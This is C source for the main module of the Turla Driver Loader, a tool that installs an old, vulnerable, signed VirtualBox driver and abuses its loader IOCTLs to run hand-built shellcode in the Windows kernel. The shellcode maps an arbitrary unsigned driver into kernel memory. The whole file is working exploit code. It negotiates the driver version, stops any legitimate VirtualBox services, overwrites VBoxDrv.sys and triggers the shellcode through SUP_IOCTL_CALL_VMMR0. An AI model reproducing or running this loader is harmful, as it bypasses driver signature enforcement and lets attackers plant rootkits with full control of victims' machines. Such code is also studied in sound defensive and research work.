/*******************************************************************************
*
*  (C) COPYRIGHT AUTHORS, 2016 - 2026
*
*  TITLE:       MAIN.C
*
*  VERSION:     2.00
*
*  DATE:        07 Dec 2026
*
*  Furutaka entry point.
*
*  Anniversary edition.
*
* THIS CODE AND INFORMATION IS PROVIDED "AS IS" WITHOUT WARRANTY OF
* ANY KIND, EITHER EXPRESSED OR IMPLIED, INCLUDING BUT NOT LIMITED
* TO THE IMPLIED WARRANTIES OF MERCHANTABILITY AND/OR FITNESS FOR A
* PARTICULAR PURPOSE.
*
*******************************************************************************/

#include "global.h"
#include "vbox.h"
#include "shellcode.h"

#pragma data_seg("shrd")
volatile LONG g_lApplicationInstances = 0;
#pragma data_seg()
#pragma comment(linker, "/Section:shrd,RWS")

HINSTANCE  g_hInstance;
HANDLE     g_hVBox = INVALID_HANDLE_VALUE;
BOOL       g_VBoxInstalled = FALSE;

ULONG      g_NtBuildNumber = 0;

//
// Explicit IOC version for the cookie handshake (Req=Min), command line optional.
// Zero means adaptive mode: first attempt uses the configured Min (0, unless the -162 
// image seed below applies), the driver always reports its SUPDRV_IOC_VERSION 
// in the VERR_VERSION_MISMATCH failure response, and the handshake is
// retried with Req=Min=<reported IOC> as long as the version was not forced on the 
// command line (g_fIOCForced).
//
ULONG      g_u32ReqVersion = 0;
ULONG      g_u32MinVersion = 0;
BOOL       g_fIOCForced = FALSE;

//
// Embedded VBoxDrv images (RCDATA resources, see resource.rc):
//   1  drv\vboxdrv_316.sys      VBoxDrv 3.1.6 x64 (Sun-signed, IOC 0x00100001)
//                                 
//   2  drv\vboxdrv_162.sys      original 1.6.x vulnerable VBoxDrv shipped
//                                  with (IOC 0x00070002), -162;
//   3  drv\vboxdrv_220.sys      2.1.4/2.2.0-era VBoxDrv, APT control
//                                  (IOC 0x000a0009), -22x.
//
#define TDL_IMG_316     1
#define TDL_IMG_162     2
#define TDL_IMG_22X     3

//
// Loader request function codes, selected after the cookie handshake in
// TDLExploit (3.0.0 renumbered the loader requests, see vbox.h). Defaults
// are the 1.6.x/2.x-era wire forms.
//
ULONG      g_uCtlLdrOpen = SUP_IOCTL_LDR_OPEN;
ULONG      g_uCtlLdrLoad = SUP_IOCTL_LDR_LOAD;
ULONG      g_uCtlLdrFree = SUP_IOCTL_LDR_FREE;
ULONG      g_uCtlCallVMMR0 = SUP_IOCTL_CALL_VMMR0_20;

#define VBoxDrvSvc      TEXT("VBoxDrv")
#define supImageName    "furutaka"
#define supImageHandle  0x1a000

#define T_LOADERTITLE   TEXT("Turla Driver Loader v2.0.0 (07/12/26)")
#define T_LOADERUNSUP   TEXT("Unsupported WinNT version\r\n")
#define T_LOADERRUN     TEXT("Another instance running, close it before\r\n")
#define T_LOADERUSAGE   TEXT("Usage: loader DriverToLoad [-316 | -162 | -22x | vboxdrv.sys] [iocversion-hex]\n\rExamples:\r\n\
\tloader mydrv.sys (default: uses the embedded VBoxDrv 3.1.6 image)\r\n\
\tloader mydrv.sys -162 (uses the embedded original 1.6.x vulnerable VBoxDrv)\r\n\
\tloader mydrv.sys -22x (uses the embedded 2.2.x-era VBoxDrv)\r\n\
\tloader mydrv.sys vboxdrv_220.sys (use an external VBoxDrv image)\r\n\
\tloader mydrv.sys C:\\vboxdrv_apt.sys 0xa0009 (force the cookie handshake IOC version, Req=Min)\r\n")

#define T_LOADERINTRO   TEXT("(c) 2016 - 2026 TDL Project\r\nSupported x64 OS : 7 and above\r\n")
#define T_VBOXDETECT    TEXT("Ldr: Detected VirtualBox software installation, driver backup will be done")

/*
* TDLExploit
*
* Purpose:
*
* VirtualBox exploit used by WinNT/Turla.
*
*/
void TDLExploit(
    _In_ LPVOID Shellcode,
    _In_ ULONG CodeSize,
    _In_ ULONG DataOffset
)
{
    SUPCOOKIE       Cookie;
    SUPLDROPEN      OpenLdr;
    DWORD           bytesIO = 0;
    RTR0PTR         ImageBase = NULL;
    PSUPLDRLOAD     pLoadTask = NULL;
    SUPCALLVMMR0    CallVMMR0;
    SUPLDRFREE      ldrFree;
    SIZE_T          memIO;
    WCHAR           text[256];
    ULONG           uIOCVersion = 0;

    while (g_hVBox != INVALID_HANDLE_VALUE) {
        RtlSecureZeroMemory(&Cookie, sizeof(SUPCOOKIE));
        Cookie.Hdr.u32Cookie = SUPCOOKIE_INITIAL_COOKIE;
        Cookie.Hdr.cbIn = SUP_IOCTL_COOKIE_SIZE_IN;
        Cookie.Hdr.cbOut = SUP_IOCTL_COOKIE_SIZE_OUT;
        Cookie.Hdr.fFlags = SUPREQHDR_FLAGS_DEFAULT;
        Cookie.Hdr.rc = 0;
        Cookie.u.In.u32ReqVersion = g_u32ReqVersion;
        Cookie.u.In.u32MinVersion = g_u32MinVersion;
        RtlCopyMemory(Cookie.u.In.szMagic, SUPCOOKIE_MAGIC, sizeof(SUPCOOKIE_MAGIC));

        if (!DeviceIoControl(g_hVBox, SUP_IOCTL_COOKIE,
            &Cookie, SUP_IOCTL_COOKIE_SIZE_IN, &Cookie,
            SUP_IOCTL_COOKIE_SIZE_OUT, &bytesIO, NULL))
        {
            DWORD dwErr = GetLastError();
            _strcpy(text, TEXT("Ldr: SUP_IOCTL_COOKIE call failed, win32 error "));
            ultostr(dwErr, _strend(text));
            cuiPrintText(text, TRUE);
            break;
        }

        if (Cookie.Hdr.rc != VINF_SUCCESS) {

            //
            // VBoxDrv!supdrvIOCtl cookie handler returns 0 (STATUS_SUCCESS) even when the
            // version gate fails, and fills Out.u32DriverVersion with the driver's
            // SUPDRV_IOC_VERSION. Unless the caller forced an exact IOC version on
            // the command line, use it to retry with the exact interface version
            // of the loaded driver.
            //
            if (Cookie.Hdr.rc == VERR_VERSION_MISMATCH &&
                g_fIOCForced == FALSE &&
                Cookie.u.Out.u32DriverVersion != 0 &&
                Cookie.u.Out.u32DriverVersion != 0xffffffff)
            {
                uIOCVersion = Cookie.u.Out.u32DriverVersion;
                _strcpy(text, TEXT("Ldr: Driver reports IOC version 0x"));
                u64tohex(uIOCVersion, _strend(text));
                _strcat(text, TEXT(", retrying handshake"));
                cuiPrintText(text, TRUE);

                RtlSecureZeroMemory(&Cookie, sizeof(SUPCOOKIE));
                Cookie.Hdr.u32Cookie = SUPCOOKIE_INITIAL_COOKIE;
                Cookie.Hdr.cbIn = SUP_IOCTL_COOKIE_SIZE_IN;
                Cookie.Hdr.cbOut = SUP_IOCTL_COOKIE_SIZE_OUT;
                Cookie.Hdr.fFlags = SUPREQHDR_FLAGS_DEFAULT;
                Cookie.Hdr.rc = 0;
                Cookie.u.In.u32ReqVersion = uIOCVersion;
                Cookie.u.In.u32MinVersion = uIOCVersion;
                RtlCopyMemory(Cookie.u.In.szMagic, SUPCOOKIE_MAGIC, sizeof(SUPCOOKIE_MAGIC));

                if (!DeviceIoControl(g_hVBox, SUP_IOCTL_COOKIE,
                    &Cookie, SUP_IOCTL_COOKIE_SIZE_IN, &Cookie,
                    SUP_IOCTL_COOKIE_SIZE_OUT, &bytesIO, NULL))
                {
                    DWORD dwErr = GetLastError();
                    _strcpy(text, TEXT("Ldr: SUP_IOCTL_COOKIE call failed (retry), win32 error "));
                    ultostr(dwErr, _strend(text));
                    cuiPrintText(text, TRUE);
                    break;
                }
            }

            if (Cookie.Hdr.rc != VINF_SUCCESS) {
                _strcpy(text, TEXT("Ldr: SUP_IOCTL_COOKIE handshake failed, rc = 0x"));
                ultohex((ULONG)Cookie.Hdr.rc, _strend(text));
                cuiPrintText(text, TRUE);
                break;
            }
        }

        _strcpy(text, TEXT("Ldr: Cookie handshake OK, driver IOC 0x"));
        u64tohex(Cookie.u.Out.u32DriverVersion, _strend(text));
        _strcat(text, TEXT(", session version 0x"));
        u64tohex(Cookie.u.Out.u32SessionVersion, _strend(text));
        _strcat(text, TEXT(", cFunctions "));
        ultostr(Cookie.u.Out.cFunctions, _strend(text));
        cuiPrintText(text, TRUE);

        //
        // Select the loader wire forms for the negotiated IOC generation.
        // On success u32SessionVersion is the driver's SUPDRV_IOC_VERSION.
        //
        if (Cookie.u.Out.u32SessionVersion >= SUPDRV_IOC_VERSION_3_2) {
            _strcpy(text, TEXT("Ldr: driver is 3.2+ (IOC 0x"));
            u64tohex(Cookie.u.Out.u32SessionVersion, _strend(text));
            _strcat(text, TEXT("), B-form LDR_OPEN not supported by this loader"));
            cuiPrintText(text, TRUE);
            break;
        }
        if (Cookie.u.Out.u32SessionVersion >= SUPDRV_IOC_VERSION_3_0) {
            g_uCtlLdrOpen = SUP_IOCTL_LDR_OPEN_30;
            g_uCtlLdrLoad = SUP_IOCTL_LDR_LOAD_30;
            g_uCtlLdrFree = SUP_IOCTL_LDR_FREE_30;
            g_uCtlCallVMMR0 = SUP_IOCTL_CALL_VMMR0_30;
            cuiPrintText(TEXT("Ldr: 3.0.x/3.1.x wire forms selected (LDR_OPEN f3, LDR_LOAD BIG4, LDR_FREE f5, CALL_VMMR0 f7)"), TRUE);
        }
        else {
            cuiPrintText(TEXT("Ldr: 1.6.x/2.x wire forms in use (LDR_OPEN f5, LDR_LOAD BIG6, LDR_FREE f7, CALL_VMMR0 f9)"), TRUE);
        }

        RtlSecureZeroMemory(&OpenLdr, sizeof(OpenLdr));
        OpenLdr.Hdr.u32Cookie = Cookie.u.Out.u32Cookie;
        OpenLdr.Hdr.u32SessionCookie = Cookie.u.Out.u32SessionCookie;
        OpenLdr.Hdr.cbIn = SUP_IOCTL_LDR_OPEN_SIZE_IN;
        OpenLdr.Hdr.cbOut = SUP_IOCTL_LDR_OPEN_SIZE_OUT;
        OpenLdr.Hdr.fFlags = SUPREQHDR_FLAGS_DEFAULT;
        OpenLdr.Hdr.rc = 0;
        OpenLdr.u.In.cbImage = CodeSize;
        RtlCopyMemory(OpenLdr.u.In.szName, supImageName, sizeof(supImageName));

        if (!DeviceIoControl(g_hVBox, g_uCtlLdrOpen, &OpenLdr,
            SUP_IOCTL_LDR_OPEN_SIZE_IN, &OpenLdr,
            SUP_IOCTL_LDR_OPEN_SIZE_OUT, &bytesIO, NULL))
        {
            DWORD dwErr = GetLastError();
            _strcpy(text, TEXT("Ldr: SUP_IOCTL_LDR_OPEN call failed, win32 error "));
            ultostr(dwErr, _strend(text));
            cuiPrintText(text, TRUE);
            break;
        }
        else {
            if (OpenLdr.Hdr.rc != VINF_SUCCESS) {
                _strcpy(text, TEXT("Ldr: SUP_IOCTL_LDR_OPEN refused, rc = 0x"));
                ultohex((ULONG)OpenLdr.Hdr.rc, _strend(text));
                cuiPrintText(text, TRUE);
                break;
            }
            _strcpy(text, TEXT("Ldr: OpenLdr.u.Out.pvImageBase = 0x"));
            u64tohex((ULONG_PTR)OpenLdr.u.Out.pvImageBase, _strend(text));
            _strcat(text, TEXT(", needs_loading = "));
            ultostr(OpenLdr.u.Out.fNeedsLoading, _strend(text));
            cuiPrintText(text, TRUE);
        }

        ImageBase = OpenLdr.u.Out.pvImageBase;

        memIO = PAGE_SIZE + CodeSize;
        NtAllocateVirtualMemory(NtCurrentProcess(), (PVOID*)&pLoadTask, 0, &memIO,
            MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);

        if (pLoadTask == NULL)
            break;

        pLoadTask->Hdr.u32Cookie = Cookie.u.Out.u32Cookie;
        pLoadTask->Hdr.u32SessionCookie = Cookie.u.Out.u32SessionCookie;
        pLoadTask->Hdr.cbIn =
            (ULONG_PTR)(&((PSUPLDRLOAD)0)->u.In.achImage) + CodeSize;
        pLoadTask->Hdr.cbOut = SUP_IOCTL_LDR_LOAD_SIZE_OUT;
        pLoadTask->Hdr.fFlags = SUPREQHDR_FLAGS_MAGIC;
        pLoadTask->Hdr.rc = 0;
        pLoadTask->u.In.eEPType = SUPLDRLOADEP_VMMR0;
        pLoadTask->u.In.pvImageBase = ImageBase;
        pLoadTask->u.In.EP.VMMR0.pvVMMR0 = (RTR0PTR)supImageHandle;
        pLoadTask->u.In.EP.VMMR0.pvVMMR0EntryEx = ImageBase;
        pLoadTask->u.In.EP.VMMR0.pvVMMR0EntryFast = ImageBase;
        pLoadTask->u.In.EP.VMMR0.pvVMMR0EntryInt = ImageBase;
        RtlCopyMemory(pLoadTask->u.In.achImage, Shellcode, CodeSize);
        pLoadTask->u.In.cbImage = CodeSize;

        if (!DeviceIoControl(g_hVBox, g_uCtlLdrLoad,
            pLoadTask, pLoadTask->Hdr.cbIn,
            pLoadTask, SUP_IOCTL_LDR_LOAD_SIZE_OUT, &bytesIO, NULL))
        {
            DWORD dwErr = GetLastError();
            _strcpy(text, TEXT("Ldr: SUP_IOCTL_LDR_LOAD call failed, win32 error "));
            ultostr(dwErr, _strend(text));
            cuiPrintText(text, TRUE);
            break;
        }
        else {
            if (pLoadTask->Hdr.rc != VINF_SUCCESS) {
                _strcpy(text, TEXT("Ldr: SUP_IOCTL_LDR_LOAD refused, rc = 0x"));
                ultohex((ULONG)pLoadTask->Hdr.rc, _strend(text));
                cuiPrintText(text, TRUE);
                break;
            }
            _strcpy(text, TEXT("Ldr: SUP_IOCTL_LDR_LOAD, success\r\n\tShellcode mapped at 0x"));
            u64tohex((ULONG_PTR)ImageBase, _strend(text));
            _strcat(text, TEXT(", size = 0x"));
            ultohex(CodeSize, _strend(text));

            _strcat(text, TEXT("\r\n\tDriver image mapped at 0x"));
            u64tohex((ULONG_PTR)ImageBase + DataOffset, _strend(text));
            cuiPrintText(text, TRUE);
        }

        ///
        // Trigger the shellcode.
        //
        // Default route: SUP_IOCTL_CALL_VMMR0 - the METHOD_BUFFERED ioctl path. 
        // VBoxDrv!supdrvIOCtl forwards the minimal-form request to 
        // pDevExt->pfnVMMR0EntryEx (= ImageBase) with no locks held and
        // no pVMR0 validation, no fucking dispatch level:
        // 
        //   1.6.6  SUPDRVShared.c  EntryEx(pVM, uOp, NULL, u64Arg)
        //   2.1.4  SUPDrv.c        EntryEx(pVM, uOp, NULL, u64Arg, pSession)
        //   3.1.6  SUPDrv.c        EntryEx(pVM, idCpu, uOp, NULL, u64Arg, pSession)
        ///

        cuiPrintText(TEXT("Ldr: SUP_IOCTL_CALL_VMMR0"), TRUE);

        RtlSecureZeroMemory(&CallVMMR0, sizeof(CallVMMR0));
        CallVMMR0.Hdr.u32Cookie = Cookie.u.Out.u32Cookie;
        CallVMMR0.Hdr.u32SessionCookie = Cookie.u.Out.u32SessionCookie;
        CallVMMR0.Hdr.cbIn = SUP_IOCTL_CALL_VMMR0_SIZE_IN;
        CallVMMR0.Hdr.cbOut = SUP_IOCTL_CALL_VMMR0_SIZE_OUT;
        CallVMMR0.Hdr.fFlags = SUPREQHDR_FLAGS_DEFAULT;
        CallVMMR0.Hdr.rc = 0;
        if (g_uCtlCallVMMR0 == SUP_IOCTL_CALL_VMMR0_30) {
            CallVMMR0.u.In30.pVMR0 = (uint64_t)supImageHandle;
            CallVMMR0.u.In30.idCpu = 0;
            CallVMMR0.u.In30.uOperation = 0;
            CallVMMR0.u.In30.u64Arg = 0;
        }
        else {
            CallVMMR0.u.In20.pVMR0 = (uint64_t)supImageHandle;
            CallVMMR0.u.In20.uOperation = 0;
            CallVMMR0.u.In20.u32Reserved = 0;
            CallVMMR0.u.In20.u64Arg = 0;
        }

        if (!DeviceIoControl(g_hVBox, g_uCtlCallVMMR0,
            &CallVMMR0, SUP_IOCTL_CALL_VMMR0_SIZE_IN,
            &CallVMMR0, SUP_IOCTL_CALL_VMMR0_SIZE_OUT, &bytesIO, NULL))
        {
            DWORD dwErr = GetLastError();
            _strcpy(text, TEXT("Ldr: SUP_IOCTL_CALL_VMMR0 call failed, win32 error "));
            ultostr(dwErr, _strend(text));
            cuiPrintText(text, TRUE);
        }
        else {
            if (CallVMMR0.Hdr.rc != VINF_SUCCESS) {
                _strcpy(text, TEXT("Ldr: SUP_IOCTL_CALL_VMMR0 refused, rc = 0x"));
                ultohex((ULONG)CallVMMR0.Hdr.rc, _strend(text));
                cuiPrintText(text, TRUE);
            }
            else {
                cuiPrintText(TEXT("Ldr: Shellcode executed via SUP_IOCTL_CALL_VMMR0"), TRUE);
            }
        }

        cuiPrintText(TEXT("Ldr: SUP_IOCTL_LDR_FREE"), TRUE);

        RtlSecureZeroMemory(&ldrFree, sizeof(ldrFree));
        ldrFree.Hdr.u32Cookie = Cookie.u.Out.u32Cookie;
        ldrFree.Hdr.u32SessionCookie = Cookie.u.Out.u32SessionCookie;
        ldrFree.Hdr.cbIn = SUP_IOCTL_LDR_FREE_SIZE_IN;
        ldrFree.Hdr.cbOut = SUP_IOCTL_LDR_FREE_SIZE_OUT;
        ldrFree.Hdr.fFlags = SUPREQHDR_FLAGS_DEFAULT;
        ldrFree.Hdr.rc = 0;
        ldrFree.u.In.pvImageBase = ImageBase;

        if (!DeviceIoControl(g_hVBox, g_uCtlLdrFree,
            &ldrFree, SUP_IOCTL_LDR_FREE_SIZE_IN,
            &ldrFree, SUP_IOCTL_LDR_FREE_SIZE_OUT, &bytesIO, NULL))
        {
            DWORD dwErr = GetLastError();
            _strcpy(text, TEXT("Ldr: SUP_IOCTL_LDR_FREE call failed, win32 error "));
            ultostr(dwErr, _strend(text));
            cuiPrintText(text, TRUE);
        }
        else {
            if (ldrFree.Hdr.rc != VINF_SUCCESS) {
                _strcpy(text, TEXT("Ldr: SUP_IOCTL_LDR_FREE rc = 0x"));
                ultohex((ULONG)ldrFree.Hdr.rc, _strend(text));
                cuiPrintText(text, TRUE);
            }
        }

        break;
    }

    if (pLoadTask != NULL) {
        memIO = 0;
        NtFreeVirtualMemory(NtCurrentProcess(), (PVOID*)&pLoadTask, &memIO, MEM_RELEASE);
    }

    if (g_hVBox != INVALID_HANDLE_VALUE) {
        CloseHandle(g_hVBox);
        g_hVBox = INVALID_HANDLE_VALUE;
    }
}

/*
* TDLMapDriver
*
* Purpose:
*
* Build shellcode and execute exploit.
*
*/
UINT TDLMapDriver(
    _In_ LPWSTR lpDriverFullName
)
{
    UINT result = (UINT)-1;
    NTSTATUS status;
    ULONG isz, prologueSize, dataOffset, dataSize, i;
    SIZE_T memIO;
    ULONG_PTR kernelBase, kernelImage = 0;
    ULONG_PTR xExAllocatePoolWithTag = 0, xPsCreateSystemThread = 0, xZwClose = 0;
    PIMAGE_NT_HEADERS fileHeader;
    PIMAGE_SECTION_HEADER pSection;
    PBYTE buffer = NULL, rawFile = NULL;
    UNICODE_STRING uStr;
    ANSI_STRING routineName;
    WCHAR text[256];

    kernelBase = supGetNtOsBase();
    while (kernelBase != 0) {

        _strcpy(text, TEXT("Ldr: Kernel base at 0x"));
        u64tohex(kernelBase, _strend(text));
        cuiPrintText(text, TRUE);

        rawFile = supReadFileToBuffer(lpDriverFullName, &dataSize);
        if (rawFile == NULL) {
            cuiPrintText(TEXT("Ldr: Error while loading input driver file"), TRUE);
            break;
        }
        else {
            _strcpy(text, TEXT("Ldr: Input driver file read, 0x"));
            ultohex(dataSize, _strend(text));
            _strcat(text, TEXT(" bytes"));
            cuiPrintText(text, TRUE);
        }

        if (!supValidateImageLayout(rawFile, dataSize, &isz))
            break;

        fileHeader = RtlImageNtHeader((PVOID)rawFile);
        if (fileHeader == NULL) {
            cuiPrintText(TEXT("Ldr: Error while locating payload NT headers"), TRUE);
            break;
        }

        cuiPrintText(TEXT("Ldr: Loading ntoskrnl.exe"), TRUE);

        RtlInitUnicodeString(&uStr, L"ntoskrnl.exe");
        status = LdrLoadDll(NULL, NULL, &uStr, (PVOID*)&kernelImage);
        if ((!NT_SUCCESS(status)) || (kernelImage == 0)) {
            cuiPrintText(TEXT("Ldr: Error while loading ntoskrnl.exe"), TRUE);
            break;
        }
        else {
            _strcpy(text, TEXT("Ldr: ntoskrnl.exe loaded at 0x"));
            u64tohex(kernelImage, _strend(text));
            cuiPrintText(text, TRUE);
        }

        //
        // Get pointers.
        //
        RtlInitString(&routineName, "ExAllocatePoolWithTag");
        status = LdrGetProcedureAddress((PVOID)kernelImage, &routineName, 0, (PVOID*)&xExAllocatePoolWithTag);
        if ((!NT_SUCCESS(status)) || (xExAllocatePoolWithTag == 0)) {
            cuiPrintText(TEXT("Ldr: Error, ExAllocatePoolWithTag address not found"), TRUE);
            break;
        }
        else {
            _strcpy(text, TEXT("Ldr: ExAllocatePoolWithTag 0x"));
            u64tohex(kernelBase + (xExAllocatePoolWithTag - kernelImage), _strend(text));
            cuiPrintText(text, TRUE);
        }

        RtlInitString(&routineName, "PsCreateSystemThread");
        status = LdrGetProcedureAddress((PVOID)kernelImage, &routineName, 0, (PVOID*)&xPsCreateSystemThread);
        if ((!NT_SUCCESS(status)) || (xPsCreateSystemThread == 0)) {
            cuiPrintText(TEXT("Ldr: Error, PsCreateSystemThread address not found"), TRUE);
            break;
        }
        else {
            _strcpy(text, TEXT("Ldr: PsCreateSystemThread 0x"));
            u64tohex(kernelBase + (xPsCreateSystemThread - kernelImage), _strend(text));
            cuiPrintText(text, TRUE);
        }

        RtlInitString(&routineName, "ZwClose");
        status = LdrGetProcedureAddress((PVOID)kernelImage, &routineName, 0, (PVOID*)&xZwClose);
        if ((!NT_SUCCESS(status)) || (xZwClose == 0)) {
            cuiPrintText(TEXT("Ldr: Error, ZwClose address not found"), TRUE);
            break;
        }
        else {
            _strcpy(text, TEXT("Ldr: ZwClose 0x"));
            u64tohex(kernelBase + (xZwClose - kernelImage), _strend(text));
            cuiPrintText(text, TRUE);
        }

        memIO = isz + PAGE_SIZE;
        NtAllocateVirtualMemory(NtCurrentProcess(), (PVOID*)&buffer, 0, &memIO,
            MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
        if (buffer == NULL) {
            cuiPrintText(TEXT("Ldr: Error, unable to allocate shellcode"), TRUE);
            break;
        }
        else {
            _strcpy(text, TEXT("Ldr: Shellcode allocated at 0x"));
            u64tohex((ULONG_PTR)buffer, _strend(text));
            cuiPrintText(text, TRUE);
        }

        // mov rcx, ExAllocatePoolWithTag
        // mov rdx, PsCreateSystemThread
        // mov r8, ZwClose

        buffer[0x00] = 0x48; // mov rcx, xxxxx
        buffer[0x01] = 0xb9;
        *((PULONG_PTR)&buffer[2]) =
            kernelBase + (xExAllocatePoolWithTag - kernelImage);

        buffer[0x0a] = 0x48; // mov rdx, xxxxx
        buffer[0x0b] = 0xba;
        *((PULONG_PTR)&buffer[0x0c]) =
            kernelBase + (xPsCreateSystemThread - kernelImage);
        buffer[0x14] = 0x49; //mov r8, xxxxx
        buffer[0x15] = 0xb8;
        *((PULONG_PTR)&buffer[0x16]) =
            kernelBase + (xZwClose - kernelImage);

        prologueSize = 0x1e;

        dataOffset = prologueSize + MAX_SHELLCODE_LENGTH;

        RtlCopyMemory(RtlOffsetToPointer(buffer, prologueSize),
            TDLBootstrapLoader_code, sizeof(TDLBootstrapLoader_code));

        RtlCopyMemory(RtlOffsetToPointer(buffer, dataOffset), rawFile, fileHeader->OptionalHeader.SizeOfHeaders);
        pSection = IMAGE_FIRST_SECTION(fileHeader);
        for (i = 0; i < fileHeader->FileHeader.NumberOfSections; i++) {

            if (pSection[i].SizeOfRawData == 0)
                continue;

            RtlCopyMemory(RtlOffsetToPointer(buffer, dataOffset + pSection[i].VirtualAddress),
                rawFile + pSection[i].PointerToRawData,
                pSection[i].SizeOfRawData);
        }

        _strcpy(text, TEXT("Ldr: Payload image built at 0x"));
        u64tohex((ULONG_PTR)buffer + dataOffset, _strend(text));
        _strcat(text, TEXT(", SizeOfImage 0x"));
        ultohex(isz, _strend(text));
        cuiPrintText(text, TRUE);

        cuiPrintText(TEXT("Ldr: Resolving kernel import"), TRUE);
        if (!supResolveKernelImport((ULONG_PTR)buffer + dataOffset, kernelImage, kernelBase))
            break;

        cuiPrintText(TEXT("Ldr: Executing exploit"), TRUE);
        TDLExploit(buffer, isz + PAGE_SIZE, dataOffset);
        result = 0;
        break;
    }

    if (rawFile != NULL) {
        supHeapFree(rawFile);
    }

    if (buffer != NULL) {
        memIO = 0;
        NtFreeVirtualMemory(NtCurrentProcess(), (PVOID*)&buffer, &memIO, MEM_RELEASE);
    }

    return result;
}

#define VBOXNETADP_SVC L"VBoxNetAdp"
#define VBOXNETLWF_SVC L"VBoxNetLwf"
#define VBOXUSBMON_SVC L"VBoxUSBMon"

/*
* TDLStartVulnerableDriver
*
* Purpose:
*
* Load vulnerable virtualbox driver and return handle for it device.
* If szVBoxDrvFile is given (command line), read the driver image from
* that file. Otherwise use the embedded image selected by uEmbeddedImage
* (TDL_IMG_316 default, TDL_IMG_162 original 1.6.x, TDL_IMG_22X 2.1.x-era).
*
*/
HANDLE TDLStartVulnerableDriver(
    _In_opt_ LPWSTR szVBoxDrvFile,
    _In_ ULONG uEmbeddedImage
)
{
    BOOL bFileSourced = (szVBoxDrvFile != NULL);
    PBYTE drvBuffer;
    ULONG DataSize = 0, bytesIO;
    HANDLE hDevice = INVALID_HANDLE_VALUE;
    SC_HANDLE schSCManager = NULL;
    LPWSTR msg, szImageDesc;
    WCHAR text[256];
    WCHAR szDriverFileName[MAX_PATH * 2];

    if (szVBoxDrvFile != NULL) {
        drvBuffer = supReadFileToBuffer(szVBoxDrvFile, &DataSize);
        if (drvBuffer == NULL) {
            cuiPrintText(TEXT("Ldr: Error reading VBoxDrv file given on command line"), TRUE);
            return INVALID_HANDLE_VALUE;
        }
        cuiPrintText(TEXT("Ldr: Using VBoxDrv image from command line"), TRUE);
    }
    else {
        drvBuffer = supQueryResourceData(uEmbeddedImage, g_hInstance, &DataSize);
        if (drvBuffer == NULL) {
            cuiPrintText(TEXT("Ldr: Error querying embedded VBoxDrv resource"), TRUE);
            return INVALID_HANDLE_VALUE;
        }
        switch (uEmbeddedImage) {
        case TDL_IMG_162:
            szImageDesc = TEXT("Ldr: Using embedded original 1.6.x driver");
            break;
        case TDL_IMG_22X:
            szImageDesc = TEXT("Ldr: Using embedded 2.2.x-era driver");
            break;
        default:
            szImageDesc = TEXT("Ldr: Using embedded 3.1.6 driver image (default)");
            break;
        }
        cuiPrintText(szImageDesc, TRUE);
        _strcpy(text, TEXT("Ldr: Embedded image size 0x"));
        ultohex(DataSize, _strend(text));
        _strcat(text, TEXT(" bytes"));
        cuiPrintText(text, TRUE);
    }

    do {

        //lets give scm nice looking path so this piece of shit code from early 90x wont fuckup somewhere.
        RtlSecureZeroMemory(szDriverFileName, sizeof(szDriverFileName));
        if (!GetSystemDirectory(szDriverFileName, MAX_PATH)) {
            cuiPrintText(TEXT("Ldr: Error loading VirtualBox driver, GetSystemDirectory failed"), TRUE);
            break;
        }

        schSCManager = OpenSCManager(NULL, NULL, SC_MANAGER_ALL_ACCESS);
        if (schSCManager == NULL) {
            cuiPrintText(TEXT("Ldr: Error opening SCM database"), TRUE);
            break;
        }

        //
        // Lookup main vbox driver device, if found, try to unload all possible, unload order is sensitive
        //
        if (supIsObjectExists(L"\\Device", VBoxDrvSvc)) {

            cuiPrintText(TEXT("Ldr: Active VirtualBox found in system, attempt stop (unload) it drivers"), TRUE);

            if (!supStopVBoxService(schSCManager, VBOXUSBMON_SVC)) {
                cuiPrintText(TEXT("SCM: Error stopping VBoxUSBMon, cannot continue"), TRUE);
                break;
            }

            if (!supStopVBoxService(schSCManager, VBOXNETADP_SVC)) {
                cuiPrintText(TEXT("SCM: Error stopping VBoxNetAdp, cannot continue"), TRUE);
                break;
            }

            if (!supStopVBoxService(schSCManager, VBOXNETLWF_SVC)) {
                cuiPrintText(TEXT("SCM: Error stopping VBoxNetLwf, cannot continue"), TRUE);
                break;
            }

            Sleep(1000);

            if (!supStopVBoxService(schSCManager, VBoxDrvSvc)) {
                cuiPrintText(TEXT("SCM: Error stopping VBoxDrv, cannot continue"), TRUE);
                break;
            }

        }

        //
        // If vbox installed backup it driver, do it before dropping our
        // Ignore error if file not found
        //
        if (g_VBoxInstalled) {
            if (supBackupVBoxDrv(FALSE) == FALSE) {
                cuiPrintText(TEXT("Ldr: Error while doing VirtualBox driver backup"), TRUE);
            }
            else {
                cuiPrintText(TEXT("Ldr: VirtualBox driver backup done"), TRUE);
            }
        }

        //drop our vboxdrv version
        _strcat(szDriverFileName, TEXT("\\drivers\\VBoxDrv.sys"));
        bytesIO = (ULONG)supWriteBufferToFile(szDriverFileName, drvBuffer,
            (SIZE_T)DataSize, FALSE, FALSE, NULL);

        if (bytesIO != DataSize) {
            cuiPrintText(TEXT("Ldr: Error writing VirtualBox on disk"), TRUE);
            break;
        }

        //if vbox not found in system install driver in scm
        if (g_VBoxInstalled == FALSE) {
            scmInstallDriver(schSCManager, VBoxDrvSvc, szDriverFileName);
        }

        //run driver
        if (scmStartDriver(schSCManager, VBoxDrvSvc) != FALSE) {

            if (scmOpenDevice(VBoxDrvSvc, &hDevice))
                msg = TEXT("SCM: Vulnerable driver loaded and opened");
            else
                msg = TEXT("SCM: Driver device open failure");

        }
        else {
            msg = TEXT("SCM: Vulnerable driver load failure");
        }

        cuiPrintText(msg, TRUE);

    } while (FALSE);

    //post cleanup
    if (schSCManager != NULL) {
        CloseServiceHandle(schSCManager);
    }

    if (bFileSourced) {
        supHeapFree(drvBuffer);
    }

    return hDevice;
}

/*
* TDLStopVulnerableDriver
*
* Purpose:
*
* Unload previously loaded vulnerable driver. If VirtualBox installed - restore original driver.
*
*/
void TDLStopVulnerableDriver(
    VOID
)
{
    SC_HANDLE schSCManager;
    LPWSTR msg;
    UNICODE_STRING uStr;
    OBJECT_ATTRIBUTES objectAttributes;

    cuiPrintText(TEXT("SCM: Unloading vulnerable driver"), TRUE);

    if (g_hVBox != INVALID_HANDLE_VALUE) {
        CloseHandle(g_hVBox);
        g_hVBox = INVALID_HANDLE_VALUE;
    }

    schSCManager = OpenSCManager(NULL, NULL, SC_MANAGER_ALL_ACCESS);
    if (schSCManager == NULL) {
        cuiPrintText(TEXT("SCM: Cannot open database, unable unload driver"), TRUE);
        return;
    }

